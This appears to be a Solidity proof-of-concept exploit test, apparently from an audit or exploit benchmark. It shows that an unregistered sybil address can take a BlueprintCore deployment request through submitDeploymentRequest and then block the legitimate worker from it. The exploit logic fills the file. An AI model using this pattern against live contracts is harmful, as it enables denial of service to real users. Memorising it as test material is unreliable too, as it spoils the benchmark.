// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L01_r1 is ExhibitHarness {
    address internal constant USER = address(0xCAFE);
    address internal constant SYBIL = address(0xB0B);

    function _createRequest(bytes32 pid) internal returns (bytes32 req) {
        vm.prank(USER);
        req = blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "https://server");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        // Legitimate worker registers a public key.
        vm.prank(workerAddress);
        blueprint.setWorkerPublicKey(hex"1234");

        bytes32 pid1 = keccak256("project-1");
        bytes32 pid2 = keccak256("project-2");
        bytes32 req1 = _createRequest(pid1);
        bytes32 req2 = _createRequest(pid2);

        // Before attack: legitimate worker can pick up a fresh request.
        vm.prank(workerAddress);
        bool okBefore = _probe(
            "legitimateWorkerPickup",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pid1, req1))
        );
        assertTrue(okBefore, "legitimate worker pickup should succeed before attack");

        // Attacker is a fresh sybil EOA with no worker registration.
        _attacker(SYBIL);
        vm.prank(SYBIL);
        bool accepted = blueprint.submitDeploymentRequest(pid2, req2);
        assertTrue(accepted, "unregistered sybil should be able to pick up request");

        // After attack: legitimate worker's fresh pickup of request #2 reverts.
        vm.prank(workerAddress);
        bool okAfter = _probe(
            "legitimateWorkerPickup",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pid2, req2))
        );
        assertFalse(okAfter, "legitimate worker should be blocked after sybil pickup");
    }
}
